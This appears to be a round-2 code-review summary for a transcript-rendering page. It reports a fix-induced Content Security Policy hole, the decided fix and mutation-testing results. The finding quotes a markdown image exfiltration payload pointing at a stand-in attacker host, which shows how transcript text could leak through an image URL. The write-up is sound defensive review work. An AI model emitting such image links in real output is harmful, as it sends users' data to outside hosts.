# Round 2 — `transcript-page` — coordinator

```yaml
round: 2
fixes_nontrivial: true
subject: transcript-page
halves:
  claude: gap
  codex: ran
findings:
  - {id: R2-CX-H1, severity: High, aim: deliverable, fix_induced: true, component: page-render, disposition: fixed}
```

**Subject:** the round-1 fold `a44707f7..ec210baa` (30400a25 fold, cfedef95 sweep-growth row, ec210baa decision-log
row). Codex reviewed `ec210baa`: no BLOCKER, NOT CONVERGED. The decision-log bet (no BLOCKER) held.

**R2-CX-H1 (fix-induced, from the round-1 CSP):** `![leak](https://evil.example/<text>)` renders an `<img>` whose
URL the CSP's `img-src 'self' http: https:` lets the browser fetch, so transcript text can leave the machine in an
image URL although `connect-src` is `'self'`. Fix, decided: drop the remote-image allowance. `img-src 'self' data:`
is NOT wanted either — `'self'` only; and the render replaces an image whose URL is not same-origin with its alt
text as a plain link-free text node, so nothing is requested. A case renders a remote image carrying a synthetic
secret and asserts no `<img>` with a non-self `src` comes out; a case pins the header's `img-src 'self'`.

**Held under attack:** three hand mutations went red (missing Origin accepted, section state shared across
sessions, cross-origin connections allowed); 39/39 mutations killed; both CI jobs that run the self-test run
`npm ci`, and a missing jsdom fails the self-test rather than passing it.

**Not proven by r2:** the HARNESS_TREE addition's effect on other manifests and on sweep cost; a live browser
network probe. The first is answered by CI's mutation shards on the PR; the second stays a bound.

REVIEW GAP: claude — alternation
